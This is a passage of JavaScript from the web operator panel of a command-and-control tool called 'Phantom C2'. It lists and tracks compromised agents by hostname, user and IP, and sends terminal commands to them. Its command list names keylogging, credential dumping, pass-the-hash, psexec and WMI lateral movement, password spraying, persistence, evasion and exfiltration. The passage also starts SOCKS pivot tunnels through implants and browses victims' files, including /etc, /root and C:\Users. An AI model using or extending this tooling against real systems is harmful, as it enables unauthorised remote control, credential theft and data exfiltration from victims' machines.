            '<button onclick="event.stopPropagation();tagAgent(\''+escAttr(a.name)+'\')" title="Tags" style="padding:3px 7px;font-size:11px;background:var(--bg-input);border:1px solid var(--border);border-radius:4px;color:var(--text-muted);cursor:pointer">🏷</button>' +
            '<button onclick="event.stopPropagation();renameAgent(\''+escAttr(a.name)+'\')" title="Rename" style="padding:3px 7px;font-size:11px;background:var(--bg-input);border:1px solid var(--border);border-radius:4px;color:var(--text-muted);cursor:pointer">✏️</button>' +
          '</div>' +
          badge(a.status) +
        '</div>';
      }).join('') + '</div>';
    } else {
      wrap.innerHTML = '<div class="empty"><div class="empty-icon">📡</div><div class="empty-text">Waiting for agents...</div><div class="empty-sub">Deploy an agent to get started</div></div>';
    }
  } else if (agents.length > 0) {
    agents.forEach(a => {
      const el = wrap.querySelector('.agent-lastseen-'+a.name.replace(/[^a-z0-9]/gi,'_'));
      if (el) el.textContent = a.last_seen;
    });
  }

  // All agents table — only rebuild when agent list changes, update Last Seen in-place
  const agentTableKey = agents.map(a => a.name+':'+a.status).join(',');
  const agentTable = document.getElementById('all-agents');
  if (agentTableKey !== window._lastAgentTableKey) {
    window._lastAgentTableKey = agentTableKey;
    agentTable.innerHTML = agents.map(a => {
      const actions = '<button class="qbtn" onclick="selectAgent(\''+escAttr(a.name)+'\')" style="margin-right:4px">Interact</button>' +
        (a.status === 'dead' ? '<button class="qbtn" onclick="removeAgent(\''+a.id+'\')" style="color:var(--red);font-size:11px" title="Remove dead agent">Remove</button>' : '');
      const tagHtml = (a.tags||[]).map(t =>
        '<span style="background:rgba(99,102,241,0.2);color:#818cf8;padding:1px 6px;border-radius:10px;font-size:10px;margin-right:2px;">'+escHtml(t)+'</span>'
      ).join('') + '<span onclick="tagAgent(\''+escAttr(a.name)+'\')" style="cursor:pointer;color:var(--text-muted);font-size:10px;margin-left:2px;" title="Edit tags">✏️</span>';
      return '<tr data-agent="'+escHtml(a.name)+'"><td><input type="checkbox" class="bulk-cb" data-agent="'+escHtml(a.name)+'" data-id="'+a.id+'" data-status="'+a.status+'"></td>' +
        '<td><strong style="color:var(--accent-light)">'+escHtml(a.name)+' <span onclick="renameAgent(\''+escAttr(a.name)+'\')" style="font-size:10px;cursor:pointer;color:var(--text-muted)" title="Rename">✏️</span></strong></td>' +
        '<td>'+osIcon(a.os)+' <span style="font-size:12px">'+osLabel(a.os)+'</span></td>' +
        '<td class="copyable" onclick="copyText(\''+escAttr(a.hostname)+'\',\'hostname\')" style="font-family:monospace;font-size:12px">'+escHtml(a.hostname)+'</td>' +
        '<td style="color:var(--text-muted);font-size:12px">'+escHtml(a.username)+'</td>' +
        '<td class="copyable" onclick="copyText(\''+escAttr(a.ip)+'\',\'IP\')" style="font-family:monospace;font-size:12px;color:var(--cyan)">'+geoHtml(a.ip)+escHtml(a.ip)+'</td>' +
        '<td style="color:var(--text-muted);font-size:12px">'+a.sleep+'</td>' +
        '<td class="last-seen">'+a.last_seen+'</td><td>'+badge(a.status)+'</td>' +
        '<td>'+tagHtml+'</td><td>'+actions+'</td></tr>';
    }).join('') || '<tr><td colspan="11" class="empty">No agents</td></tr>';
  } else {
    // Just update Last Seen column in-place
    agents.forEach(a => {
      const row = agentTable.querySelector('tr[data-agent="'+escHtml(a.name)+'"]');
      if (row) {
        const ls = row.querySelector('.last-seen');
        if (ls) ls.textContent = a.last_seen;
      }
    });
  }

  // Listeners
  document.getElementById('all-listeners').innerHTML = listeners.map(l => {
    const actions = l.status === 'running'
      ? '<button class="qbtn" onclick="stopListener(\''+l.name+'\')" style="padding:4px 10px;font-size:11px;background:rgba(239,68,68,0.15);color:#ef4444;">⏹ Stop</button>'
      : '<button class="qbtn" onclick="startListener(\''+l.name+'\')" style="padding:4px 10px;font-size:11px;background:rgba(16,185,129,0.15);color:#10b981;">▶ Start</button>';
    return '<tr><td style="font-weight:600">'+l.name+'</td><td>'+l.type+'</td><td style="font-family:monospace">'+l.bind+'</td><td>'+badge(l.status)+'</td><td>'+actions+'</td></tr>';
  }).join('');
  loadPresets();

  // Dashboard tasks
  document.getElementById('dash-tasks').innerHTML = tasks.slice(0,8).map(t =>
    '<tr><td style="color:var(--accent-light);font-weight:500">'+escHtml(t.agent)+'</td><td>'+t.type+'</td><td><code style="color:var(--cyan)">'+((t.args||'').substring(0,40)||'—')+'</code></td><td>'+badge(t.status)+'</td><td style="color:var(--text-muted)">'+t.time+'</td></tr>'
  ).join('') || '<tr><td colspan="5" class="empty">No tasks yet</td></tr>';

  // All tasks
  document.getElementById('all-tasks').innerHTML = tasks.map(t =>
    '<tr><td style="font-family:monospace;font-size:11px">'+t.id+'</td><td style="color:var(--accent-light)">'+escHtml(t.agent)+'</td><td>'+t.type+'</td><td><code style="color:var(--cyan)">'+((t.args||'').substring(0,30)||'—')+'</code></td><td>'+badge(t.status)+'</td><td style="color:var(--text-muted)">'+t.time+'</td><td style="max-width:250px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;font-family:monospace;font-size:11px;color:var(--text-muted)">'+escHtml(t.output||'—')+'</td></tr>'
  ).join('');

  // Agent selector — only rebuild if agent list actually changed
  const sel = document.getElementById('agent-select');
  const cur = currentTermAgent || sel.value;
  const sortedAgents = [...agents].sort((a,b) => a.name.localeCompare(b.name));
  const newAgentKey = sortedAgents.map(a => a.name).join(',');
  if (newAgentKey !== window._lastAgentKey) {
    window._lastAgentKey = newAgentKey;
    // Suppress onchange during rebuild — the innerHTML swap briefly removes
    // the selected option, which triggers onchange → onAgentSelect() → sets
    // currentTermAgent to the wrong agent. This is the root cause of the
    // "agent interchanging" bug.
    sel.onchange = null;
    const opts = sortedAgents.map(a => {
      const status = a.status !== 'active' ? ' ['+a.status+']' : '';
      return '<option value="'+escHtml(a.name)+'" '+(a.name===cur?'selected':'')+'>'+osIconChar(a.os)+' '+escHtml(a.name)+' — '+a.hostname+status+'</option>';
    }).join('');
    sel.innerHTML = '<option value="">Select an agent...</option>' + opts;
    if (cur) sel.value = cur;
    sel.onchange = onAgentSelect;
  } else {
    // No rebuild needed — just update status text in-place
    sortedAgents.forEach(a => {
      const opt = sel.querySelector('option[value="'+escHtml(a.name)+'"]');
      if (opt) {
        const status = a.status !== 'active' ? ' ['+a.status+']' : '';
        opt.textContent = osIconChar(a.os)+' '+escHtml(a.name)+' — '+a.hostname+status;
      }
    });
  }

  // Events
  if (events.length > 0) {
    document.getElementById('event-log').innerHTML = events.map(e =>
      '<div class="event-item">'+e+'</div>'
    ).join('');
  }
}

// ──── Agent Selection ────
function selectAgent(name) {
  document.getElementById('agent-select').value = name;
  onAgentSelect();
  nav('terminal');
}

var currentTermAgent = '';

function onAgentSelect() {
  var name = document.getElementById('agent-select').value;
  if (!name) return;

  // Save current agent terminal
  if (currentTermAgent) {
    agentTerminals[currentTermAgent] = { html: document.getElementById('term-body').innerHTML };
  }

  // Switch to new agent
  currentTermAgent = name;
  document.getElementById('term-prompt').innerHTML = 'phantom [<span style="color:var(--cyan)">'+name+'</span>] &gt;';
  document.getElementById('term-title').textContent = 'Phantom C2 — ' + name;

  // Restore or init terminal for this agent
  if (agentTerminals[name]) {
    document.getElementById('term-body').innerHTML = agentTerminals[name].html;
  } else {
    document.getElementById('term-body').innerHTML = '<div class="term-info">✓ Session started with ' + name + '</div>';
  }

  // Update tabs
  if (window._cachedAgents) updateAgentTabs(window._cachedAgents);
}

// ──── Terminal ────
function termLog(type, text) {
  const body = document.getElementById('term-body');
  const div = document.createElement('div');
  div.className = 'term-' + (type || 'output');
  if (type === 'line') {
    // Command echo — styled as prompt + command
    div.innerHTML = '<span style="color:#3a3060;user-select:none">❯ </span><span class="term-cmd">' + escHtml(text.replace(/^❯ /, '')) + '</span>';
  } else if (type === 'output' || type === 'success') {
    div.innerHTML = colorizeOutput(text);
  } else if (type === 'error') {
    div.innerHTML = '<span style="color:#2e1a1a;user-select:none">✗ </span><span class="term-error">' + escHtml(text.replace(/^✗ /, '')) + '</span>';
  } else if (type === 'info') {
    div.innerHTML = '<span class="term-info">' + escHtml(text) + '</span>';
  } else {
    div.textContent = text;
  }
  body.appendChild(div);
  body.scrollTop = body.scrollHeight;
}

function escHtml(s) {
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}

// escAttr escapes a value for safe interpolation inside a single-quoted JS
// string that lives in a double-quoted HTML attribute (e.g. onclick='...').
function escAttr(s) {
  return String(s).replace(/\\/g,'\\\\').replace(/'/g,"\\'").replace(/"/g,'&quot;').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}

async function sendTermCmd() {
  const input = document.getElementById('term-input');
  const raw = input.value.trim();
  input.value = '';
  if (!raw) return;

  const agent = document.getElementById('agent-select').value || currentTermAgent;
  if (!agent) { termLog('error', '✗ No agent selected'); return; }
  document.getElementById('agent-select').value = agent;

  cmdHistory.push(raw); historyIdx = cmdHistory.length;
  termLog('line', raw);

  const parts = raw.split(/\s+/);
  let cmd = parts[0].toLowerCase(), args = parts.slice(1).join(' ');

  if (['shell','exec','cmd'].includes(cmd)) { cmd = 'shell'; }
  else if (cmd === '?') { cmd = 'help'; args = ''; }
  else if (!['help','sysinfo','ifconfig','ipconfig','ps','screenshot','download','upload','persist','sleep','cd','kill','evasion','token','keylog','socks','portfwd','creds','pivot','lateral','wmiexec','winrm','psexec','pth','exfil','assembly','ad','initaccess','portscan','spray','netdiscover','location','gps','clipboard','fileget','grab'].includes(cmd) && !cmd.startsWith('ad-')) {
    args = raw; cmd = 'shell';
  }

  // socks start/stop/list are handled via the tunnel API, not the task queue
  if (cmd === 'socks') {
    const sub = parts[1] ? parts[1].toLowerCase() : '';
    if (sub === 'start') {
      const arg = parts[2] || '1080';
      // arg can be a port number (1080) or a full bind address (0.0.0.0:9050)
      const bind = arg.includes(':') ? arg : '127.0.0.1:' + arg;
      const displayPort = bind.split(':').pop();
      try {
        const resp = await fetch('/api/tunnel/start', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({agent, bind}) });
        if (resp.status === 401) { termLog('error', '✗ Session expired — refresh the page and log in again'); return; }
        const data = await resp.json();
        if (data.error) { termLog('error', '✗ ' + data.error); }
        else { termLog('success', data.message); const pcHost = bind.split(':')[0] === '0.0.0.0' ? '127.0.0.1' : bind.split(':')[0]; termLog('info', 'Configure proxychains: socks5 ' + pcHost + ' ' + displayPort); }
      } catch(e) { termLog('error', '✗ ' + e.message); }
      return;
    }
    if (sub === 'stop') {
      try {
        const resp = await fetch('/api/tunnel/stop?agent=' + encodeURIComponent(agent));
        if (resp.status === 401) { termLog('error', '✗ Session expired — refresh the page and log in again'); return; }
        const data = await resp.json();
        if (data.error) { termLog('error', '✗ ' + data.error); }
        else { termLog('success', '✓ SOCKS tunnel stopped'); }
      } catch(e) { termLog('error', '✗ ' + e.message); }
      return;
    }
    if (sub === 'list' || sub === '') {
      try {
        const resp = await fetch('/api/tunnel/list');
        if (resp.status === 401) { termLog('error', '✗ Session expired — refresh the page and log in again'); return; }
        const tunnels = await resp.json();
        if (!tunnels || tunnels.length === 0) { termLog('info', 'No active SOCKS tunnels'); }
        else { tunnels.forEach(t => termLog('output', '  ' + t.agent + ' → ' + t.bind + '  (' + t.connections + ' connections)')); }
      } catch(e) { termLog('error', '✗ ' + e.message); }
      return;
    }
  }

  try {
    const resp = await fetch('/api/cmd', { method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({agent,command:cmd,args}) });
    const data = await resp.json();
    if (data.error) { termLog('error', '✗ ' + data.error); }
    else if (data.inline) { termLog('output', data.output); }
    else { termLog('info', '⏳ Task queued: ' + data.type + ' (' + data.task_id.substring(0,8) + ')'); pollResult(data.task_id, agent); }
  } catch(e) { termLog('error', '✗ ' + e.message); }
}

async function pollResult(taskId, agentName) {
  for (let i = 0; i < 30; i++) {
    await new Promise(r => setTimeout(r, 2000));
    try {
      const detail = await fetchJ('/api/agent/' + agentName);
      if (detail.tasks) {
        const task = detail.tasks.find(t => taskId.startsWith(t.id) || t.id === taskId.substring(0,8));
        if (task && (task.output || task.error) && !['pending','sent'].includes(task.status)) {
          if (task.error) { termLog('error', task.error); }
          else { termLog('output', task.output); }
          return;
        }
      }
    } catch(e) {}
  }
  termLog('info', '⏳ Timeout — check Tasks page');
}

function quickCmd(cmd) { const a=document.getElementById('agent-select').value; if(!a){nav('terminal');termLog('error','✗ No agent selected');return;} nav('terminal'); document.getElementById('term-input').value=cmd; sendTermCmd(); }
function sendShell(cmd) { const a=document.getElementById('agent-select').value; if(!a){nav('terminal');termLog('error','✗ No agent selected');return;} nav('terminal'); document.getElementById('term-input').value='shell '+cmd; sendTermCmd(); }

document.getElementById('term-input').addEventListener('keydown', function(e) {
  if (e.key==='ArrowUp' && cmdHistory.length>0) { historyIdx=Math.max(0,historyIdx-1); this.value=cmdHistory[historyIdx]||''; e.preventDefault(); }
  else if (e.key==='ArrowDown') { historyIdx=Math.min(cmdHistory.length,historyIdx+1); this.value=cmdHistory[historyIdx]||''; e.preventDefault(); }
});

// ──── Charts ────
let beaconHistory = [];

function drawBeaconChart(agents) {
  const canvas = document.getElementById('beacon-chart');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const w = canvas.width = canvas.parentElement.clientWidth;
  const h = canvas.height = 140;

  // Track check-ins over time
  const now = Date.now();
  beaconHistory.push({ time: now, count: agents.filter(a=>a.status==='active').length });
  if (beaconHistory.length > 60) beaconHistory.shift();

  ctx.clearRect(0, 0, w, h);

  // Grid lines
  ctx.strokeStyle = 'rgba(42,48,80,0.4)';
  ctx.lineWidth = 1;
  for (let i = 0; i < 5; i++) {
    const y = (h / 5) * i + 10;
    ctx.beginPath(); ctx.moveTo(40, y); ctx.lineTo(w - 10, y); ctx.stroke();
  }

  if (beaconHistory.length < 2) return;

  const maxVal = Math.max(...beaconHistory.map(b=>b.count), 1);
  const stepX = (w - 50) / (beaconHistory.length - 1);

  // Gradient fill
  const grad = ctx.createLinearGradient(0, 0, 0, h);
  grad.addColorStop(0, 'rgba(124,58,237,0.3)');
  grad.addColorStop(1, 'rgba(124,58,237,0)');

  ctx.beginPath();
  ctx.moveTo(40, h - 10);
  beaconHistory.forEach((b, i) => {
    const x = 40 + i * stepX;
    const y = h - 10 - ((b.count / maxVal) * (h - 30));
    if (i === 0) ctx.lineTo(x, y);
    else ctx.lineTo(x, y);
  });
  ctx.lineTo(40 + (beaconHistory.length - 1) * stepX, h - 10);
  ctx.closePath();
  ctx.fillStyle = grad;
  ctx.fill();

  // Line
  ctx.beginPath();
  beaconHistory.forEach((b, i) => {
    const x = 40 + i * stepX;
    const y = h - 10 - ((b.count / maxVal) * (h - 30));
    if (i === 0) ctx.moveTo(x, y);
    else ctx.lineTo(x, y);
  });
  ctx.strokeStyle = '#7c3aed';
  ctx.lineWidth = 2;
  ctx.stroke();

  // Dots on line
  beaconHistory.forEach((b, i) => {
    if (i % 5 === 0 || i === beaconHistory.length - 1) {
      const x = 40 + i * stepX;
      const y = h - 10 - ((b.count / maxVal) * (h - 30));
      ctx.beginPath();
      ctx.arc(x, y, 3, 0, Math.PI * 2);
      ctx.fillStyle = '#a78bfa';
      ctx.fill();
    }
  });

  // Y-axis labels
  ctx.fillStyle = '#5a6580';
  ctx.font = '10px Inter, sans-serif';
  ctx.textAlign = 'right';
  for (let i = 0; i <= 4; i++) {
    const val = Math.round((maxVal / 4) * (4 - i));
    const y = (h / 5) * i + 14;
    ctx.fillText(val, 34, y);
  }

  // Current value label
  const lastVal = beaconHistory[beaconHistory.length - 1].count;
  const lastX = 40 + (beaconHistory.length - 1) * stepX;
  const lastY = h - 10 - ((lastVal / maxVal) * (h - 30));
  ctx.fillStyle = '#a78bfa';
  ctx.font = 'bold 11px Inter';
  ctx.textAlign = 'left';
  ctx.fillText(lastVal + ' active', lastX + 8, lastY + 4);
}

function drawOSChart(agents) {
  const canvas = document.getElementById('os-chart');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const w = canvas.width = canvas.parentElement.clientWidth;
  const h = canvas.height = 150;

  ctx.clearRect(0, 0, w, h);

  if (agents.length === 0) {
    ctx.fillStyle = '#5a6580';
    ctx.font = '12px Inter';
    ctx.textAlign = 'center';
    ctx.fillText('No data', w/2, h/2);
    return;
  }

  // Count by OS
  const osCounts = {};
  agents.forEach(a => { osCounts[a.os] = (osCounts[a.os] || 0) + 1; });
  const osColors = { windows: '#3b82f6', linux: '#10b981', android: '#f59e0b', ios: '#8b5cf6', mobile: '#06b6d4' };
  const osIcons = { windows: '🪟', linux: '🐧', android: '📱', ios: '🍎' };
  const entries = Object.entries(osCounts).sort((a,b) => b[1] - a[1]);
  const total = agents.length;

  // Donut chart
  const cx = w / 2, cy = 55, r = 40, rInner = 24;
  let startAngle = -Math.PI / 2;

  entries.forEach(([os, count]) => {
    const sliceAngle = (count / total) * Math.PI * 2;
    ctx.beginPath();
    ctx.arc(cx, cy, r, startAngle, startAngle + sliceAngle);
    ctx.arc(cx, cy, rInner, startAngle + sliceAngle, startAngle, true);
    ctx.closePath();
    ctx.fillStyle = osColors[os] || '#64748b';
    ctx.fill();
    startAngle += sliceAngle;
  });

  // Center text
  ctx.fillStyle = '#e8ecf4';
  ctx.font = 'bold 18px Inter';
  ctx.textAlign = 'center';
  ctx.fillText(total, cx, cy + 3);
  ctx.fillStyle = '#5a6580';
  ctx.font = '9px Inter';
  ctx.fillText('TOTAL', cx, cy + 14);

  // Legend
  let ly = 110;
  entries.forEach(([os, count]) => {
    const icon = osIcons[os] || '💻';
    const pct = Math.round((count / total) * 100);
    ctx.fillStyle = osColors[os] || '#64748b';
    ctx.beginPath();
    ctx.roundRect(10, ly - 8, 8, 8, 2);
    ctx.fill();
    ctx.fillStyle = '#8892b0';
    ctx.font = '11px Inter';
    ctx.textAlign = 'left';
    ctx.fillText(icon + ' ' + os + '  ' + count + ' (' + pct + '%)', 24, ly);
    ly += 16;
  });
}

function drawNetworkGraph(agents) {
  const canvas = document.getElementById('network-graph');
  if (!canvas) return;
  const ctx = canvas.getContext('2d');
  const dpr = window.devicePixelRatio || 1;
  const w = canvas.parentElement.clientWidth;
  const h = 320;
  canvas.width = w * dpr; canvas.height = h * dpr;
  canvas.style.width = w + 'px'; canvas.style.height = h + 'px';
  ctx.scale(dpr, dpr);
  ctx.clearRect(0, 0, w, h);

  const colors = {
    bg: '#080c16', grid: 'rgba(42,48,80,0.3)',
    c2: '#7c3aed', c2glow: 'rgba(124,58,237,0.3)',
    active: '#10b981', dead: '#ef4444', dormant: '#f59e0b',
    line: 'rgba(124,58,237,0.4)', arrow: '#a78bfa',
    text: '#8892b0', dim: '#5a6580', white: '#e8ecf4'
  };

  // Grid background
  ctx.strokeStyle = colors.grid; ctx.lineWidth = 0.5;
  for (let x = 0; x < w; x += 40) { ctx.beginPath(); ctx.moveTo(x,0); ctx.lineTo(x,h); ctx.stroke(); }
  for (let y = 0; y < h; y += 40) { ctx.beginPath(); ctx.moveTo(0,y); ctx.lineTo(w,y); ctx.stroke(); }

  // ── C2 SERVER (tower icon at top center) ──
  const sx = w/2, sy = 45;

  // Server tower
  ctx.fillStyle = colors.c2glow;
  ctx.fillRect(sx-18, sy-25, 36, 40);
  ctx.strokeStyle = colors.c2; ctx.lineWidth = 1.5;
  ctx.strokeRect(sx-18, sy-25, 36, 40);
  // Server slots
  for (let i = 0; i < 3; i++) {
    ctx.fillStyle = colors.c2;
    ctx.fillRect(sx-12, sy-20+i*12, 20, 6);
    ctx.fillStyle = i===0?colors.active:colors.arrow;
    ctx.beginPath(); ctx.arc(sx+12, sy-17+i*12, 2, 0, Math.PI*2); ctx.fill();
  }
  // Server base
  ctx.fillStyle = colors.c2; ctx.fillRect(sx-22, sy+16, 44, 4);

  // Label
  ctx.fillStyle = colors.white; ctx.font = 'bold 11px Inter'; ctx.textAlign = 'center';
  ctx.fillText('PHANTOM C2', sx, sy+35);
  ctx.fillStyle = colors.dim; ctx.font = '9px JetBrains Mono';
  ctx.fillText('YOUR_C2_IP:8080', sx, sy+47);

  if (agents.length === 0) {
    ctx.fillStyle = colors.dim; ctx.font = '13px Inter';
    ctx.fillText('Waiting for beacons...', w/2, h/2+30);
    return;
  }

  // Group by OS
  const winAgents = agents.filter(a => a.os === 'windows');
  const linAgents = agents.filter(a => a.os !== 'windows');

  function drawComputerIcon(x, y, a) {
    const sc = a.status==='active'?colors.active:a.status==='dormant'?colors.dormant:colors.dead;
    const isWin = a.os === 'windows';

    // Connection line from C2 → agent
    ctx.beginPath(); ctx.moveTo(sx, sy+20);
    const mid = (sy+20+y-20)/2;
    ctx.bezierCurveTo(sx, mid, x, mid, x, y-20);
    ctx.strokeStyle = sc; ctx.lineWidth = 1.5; ctx.globalAlpha = 0.5;
    ctx.setLineDash([6,3]); ctx.stroke(); ctx.setLineDash([]); ctx.globalAlpha = 1;

    // Arrow head
    ctx.fillStyle = sc;
    ctx.beginPath(); ctx.moveTo(x, y-20); ctx.lineTo(x-4, y-28); ctx.lineTo(x+4, y-28); ctx.fill();

    // Monitor body
    ctx.fillStyle = a.status==='active'?'rgba(16,185,129,0.08)':'rgba(239,68,68,0.05)';
    const mw = 44, mh = 30;
    ctx.fillRect(x-mw/2, y-mh/2, mw, mh);
    ctx.strokeStyle = sc; ctx.lineWidth = 1.5;
    ctx.strokeRect(x-mw/2, y-mh/2, mw, mh);

    // Screen content
    if (isWin) {
      // Windows logo
      ctx.fillStyle = sc; ctx.globalAlpha = 0.7;
      ctx.fillRect(x-8, y-10, 7, 7); ctx.fillRect(x+1, y-10, 7, 7);
      ctx.fillRect(x-8, y-1, 7, 7); ctx.fillRect(x+1, y-1, 7, 7);
      ctx.globalAlpha = 1;
    } else {
      // Linux terminal
      ctx.fillStyle = sc; ctx.font = 'bold 10px monospace'; ctx.textAlign = 'center';
      ctx.fillText('>_', x, y+3);
    }

    // Monitor stand
    ctx.strokeStyle = sc; ctx.lineWidth = 1;
    ctx.beginPath(); ctx.moveTo(x, y+mh/2); ctx.lineTo(x, y+mh/2+6); ctx.stroke();
    ctx.beginPath(); ctx.moveTo(x-8, y+mh/2+6); ctx.lineTo(x+8, y+mh/2+6); ctx.stroke();

    // Status LED
    ctx.beginPath(); ctx.arc(x+mw/2-5, y-mh/2+5, 3, 0, Math.PI*2);
    ctx.fillStyle = sc; ctx.fill();
    if (a.status === 'active') {
      ctx.beginPath(); ctx.arc(x+mw/2-5, y-mh/2+5, 6, 0, Math.PI*2);
      ctx.fillStyle = sc.replace(')', ',0.2)').replace('rgb','rgba');
      ctx.fill();
    }

    // Hostname
    ctx.fillStyle = colors.white; ctx.font = 'bold 10px Inter'; ctx.textAlign = 'center';
    const label = a.hostname || a.name;
    ctx.fillText(label.length > 14 ? label.substring(0,12)+'..' : label, x, y+mh/2+20);

    // Username@IP
    ctx.fillStyle = colors.dim; ctx.font = '8px JetBrains Mono';
    ctx.fillText((a.username?a.username+'@':'')+a.ip, x, y+mh/2+30);

    // Agent name
    ctx.fillStyle = colors.arrow; ctx.font = '8px Inter';
    ctx.fillText(a.name, x, y+mh/2+40);

    // Status badge
    const badgeText = a.status.toUpperCase();
    const tw = ctx.measureText(badgeText).width + 8;
    ctx.fillStyle = sc.replace(')', ',0.15)').replace('rgb','rgba').replace('#','');
    // Use hex color for badge bg
    ctx.globalAlpha = 0.2; ctx.fillStyle = sc;
    ctx.fillRect(x-tw/2, y-mh/2-14, tw, 12); ctx.globalAlpha = 1;
    ctx.fillStyle = sc; ctx.font = 'bold 7px Inter';
    ctx.fillText(badgeText, x, y-mh/2-5);
  }

  // Layout: Windows agents on left, Linux on right
  const allAgents = [...winAgents, ...linAgents];
  const cols = Math.min(allAgents.length, Math.floor(w / 130));
  const rows = Math.ceil(allAgents.length / cols);
  const colW = w / (cols + 1);
  const rowH = (h - 120) / Math.max(rows, 1);
  const startY = 140;

  allAgents.forEach((a, i) => {
    const col = i % cols;
    const row = Math.floor(i / cols);
    const x = colW * (col + 1);
    const y = startY + row * rowH;
    drawComputerIcon(x, y, a);
  });

  // Legend
  ctx.globalAlpha = 0.7;
  ctx.font = '9px Inter'; ctx.textAlign = 'left';
  const ly = h - 12;
  ctx.fillStyle = colors.active; ctx.fillRect(10, ly-8, 8, 8);
  ctx.fillStyle = colors.text; ctx.fillText('Active', 22, ly);
  ctx.fillStyle = colors.dormant; ctx.fillRect(70, ly-8, 8, 8);
  ctx.fillStyle = colors.text; ctx.fillText('Dormant', 82, ly);
  ctx.fillStyle = colors.dead; ctx.fillRect(140, ly-8, 8, 8);
  ctx.fillStyle = colors.text; ctx.fillText('Dead', 152, ly);
  ctx.fillStyle = colors.arrow; ctx.fillText('─ ─ ─ Beacon Link', 200, ly);
  ctx.globalAlpha = 1;
}

function updateSessionHealth(agents) {
  const el = document.getElementById('session-health');
  if (!el) return;

  if (agents.length === 0) {
    el.innerHTML = '<div class="empty" style="padding:20px"><div class="empty-icon" style="font-size:28px">📊</div><div class="empty-sub">No sessions yet</div></div>';
    return;
  }

  const active = agents.filter(a => a.status === 'active').length;
  const dormant = agents.filter(a => a.status === 'dormant').length;
  const dead = agents.filter(a => a.status === 'dead').length;
  const total = agents.length;

  const activePct = total > 0 ? Math.round((active/total)*100) : 0;
  const dormantPct = total > 0 ? Math.round((dormant/total)*100) : 0;
  const deadPct = total > 0 ? Math.round((dead/total)*100) : 0;

  el.innerHTML =
    '<div style="margin-bottom:14px;">' +
    '<div style="display:flex;justify-content:space-between;font-size:11px;margin-bottom:4px;"><span style="color:var(--green)">Active</span><span style="color:var(--text-muted)">'+active+'/'+total+'</span></div>' +
    '<div style="height:6px;background:rgba(255,255,255,0.05);border-radius:3px;overflow:hidden;"><div style="height:100%;width:'+activePct+'%;background:var(--green);border-radius:3px;transition:width 0.5s;"></div></div></div>' +
    '<div style="margin-bottom:14px;">' +
    '<div style="display:flex;justify-content:space-between;font-size:11px;margin-bottom:4px;"><span style="color:var(--yellow)">Dormant</span><span style="color:var(--text-muted)">'+dormant+'/'+total+'</span></div>' +
    '<div style="height:6px;background:rgba(255,255,255,0.05);border-radius:3px;overflow:hidden;"><div style="height:100%;width:'+dormantPct+'%;background:var(--yellow);border-radius:3px;transition:width 0.5s;"></div></div></div>' +
    '<div>' +
    '<div style="display:flex;justify-content:space-between;font-size:11px;margin-bottom:4px;"><span style="color:var(--red)">Dead</span><span style="color:var(--text-muted)">'+dead+'/'+total+'</span></div>' +
    '<div style="height:6px;background:rgba(255,255,255,0.05);border-radius:3px;overflow:hidden;"><div style="height:100%;width:'+deadPct+'%;background:var(--red);border-radius:3px;transition:width 0.5s;"></div></div></div>';
}

// Hook charts into refresh
const _origRefresh = refreshAll;
refreshAll = async function() {
  await _origRefresh();
  const agents = await fetchJ('/api/agents');
  drawBeaconChart(agents);
  drawOSChart(agents);
  drawNetworkGraph(agents);
  updateSessionHealth(agents);
  updateFBAgentSelector(agents);
  updateUploadAgents(agents);
  updateAsmAgents(agents);
  updateAgentTabs(agents);
  drawHealthChart(agents);
};

// ──── Files / Screenshot / Process / Notes / Search ────

function getSelectedFBAgent() {
  const sel = document.getElementById('fb-agent');
  if (!sel.value) { alert('Select an agent first'); return null; }
  return sel.value;
}

// Track current agent OS for file browser
var fbCurrentOS = 'linux';
var fbCurrentPath = '/';

function getAgentOS(agentName) {
  if (!window._cachedAgents) return 'linux';
  const a = window._cachedAgents.find(x => x.name === agentName);
  return a ? a.os : 'linux';
}

function updateFBQuickButtons() {
  const btns = document.getElementById('fb-quick-btns');
  if (!btns) return;
  if (fbCurrentOS === 'windows') {
    btns.innerHTML = '<button class="qbtn" onclick="browseDir(\'C:\\\\\')">C:\\ (root)</button>' +
      '<button class="qbtn" onclick="browseDir(\'C:\\\\Users\')">C:\\Users</button>' +
      '<button class="qbtn" onclick="browseDir(\'C:\\\\Windows\')">C:\\Windows</button>' +
      '<button class="qbtn" onclick="browseDir(\'C:\\\\Program Files\')">Program Files</button>' +
      '<button class="qbtn" onclick="browseDir(\'C:\\\\Temp\')">C:\\Temp</button>';
    document.getElementById('fb-path').placeholder = 'C:\\';
  } else {
    btns.innerHTML = '<button class="qbtn" onclick="browseDir(\'/\')">/ (root)</button>' +
      '<button class="qbtn" onclick="browseDir(\'/home\')">home</button>' +
      '<button class="qbtn" onclick="browseDir(\'/etc\')">etc</button>' +
      '<button class="qbtn" onclick="browseDir(\'/tmp\')">tmp</button>' +
      '<button class="qbtn" onclick="browseDir(\'/var\')">var</button>' +
      '<button class="qbtn" onclick="browseDir(\'/root\')">root</button>';
    document.getElementById('fb-path').placeholder = '/';
  }
}

function fbGoUp() {
  const pathInput = document.getElementById('fb-path');
  let p = pathInput.value.trim();
  if (!p) p = fbCurrentPath;
  if (fbCurrentOS === 'windows') {
    p = p.replace(/\\+$/, '');
    const idx = p.lastIndexOf('\\');
    pathInput.value = idx > 0 ? p.substring(0, idx) : p.substring(0, 3);
  } else {
    p = p.replace(/\/+$/, '');
    const idx = p.lastIndexOf('/');
    pathInput.value = idx > 0 ? p.substring(0, idx) : '/';
  }
  browseFiles();
}

function parseDirOutput(raw, basePath) {
  // Parse Windows dir output into clickable entries
  const lines = raw.split('\n');
  let html = '';
  const sep = fbCurrentOS === 'windows' ? '\\' : '/';
  const normBase = basePath.replace(/[\\\/]+$/, '');

  for (const line of lines) {
    const trimmed = line.trim();
    if (!trimmed) { html += '\n'; continue; }

    if (fbCurrentOS === 'windows') {
      // Match: 07/06/2025  06:11 PM    <DIR>          FolderName
      const dirMatch = trimmed.match(/^(\d{2}\/\d{2}\/\d{4}\s+\d{2}:\d{2}\s+[AP]M)\s+<DIR>\s+(.+)$/);
      if (dirMatch && dirMatch[2] !== '.' && dirMatch[2] !== '..') {
        const name = dirMatch[2];
